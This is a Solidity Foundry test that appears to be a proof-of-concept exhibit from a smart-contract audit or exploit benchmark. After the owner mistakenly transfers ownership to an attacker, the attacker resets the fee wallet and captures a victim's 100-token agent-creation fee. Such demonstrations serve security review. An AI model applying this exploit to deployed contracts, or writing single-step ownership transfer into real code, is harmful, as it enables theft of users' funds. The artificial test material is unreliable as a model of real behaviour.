// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";
import "forge-std/Test.sol";

contract Exploit_9108_L06_r2 is ExhibitHarness {
    address constant ATTACKER = address(0xA77AC);
    address constant VICTIM = address(0xB0B);

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _fundVictim() private {
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);
        _impact("cond_admin_action", 1);

        _attacker(ATTACKER);
        _victim(VICTIM);
        _protocol(address(blueprint));

        _setupPayment();
        _fundVictim();

        // owner mistakenly transfers ownership to attacker (single-step, no acceptance)
        blueprint.transferOwnership(ATTACKER);

        // attacker, now owner, performs a forbidden onlyOwner action (access-control bypass)
        bool ok = _bypass(
            "attackerSetsFeeWallet",
            address(blueprint),
            abi.encodeWithSignature("setFeeCollectionWalletAddress(address)", ATTACKER)
        );
        assertTrue(ok, "bypass failed");

        // victim creates agent paying fee -> fee now flows to attacker
        uint256 balBefore = mockToken.balanceOf(ATTACKER);
        vm.prank(VICTIM);
        blueprint.createAgentWithToken(
            bytes32(uint256(1)), "proposal", address(0), "url", address(mockToken)
        );
        uint256 balAfter = mockToken.balanceOf(ATTACKER);
        assertEq(balAfter - balBefore, 100e18, "attacker did not capture fee");
    }
}
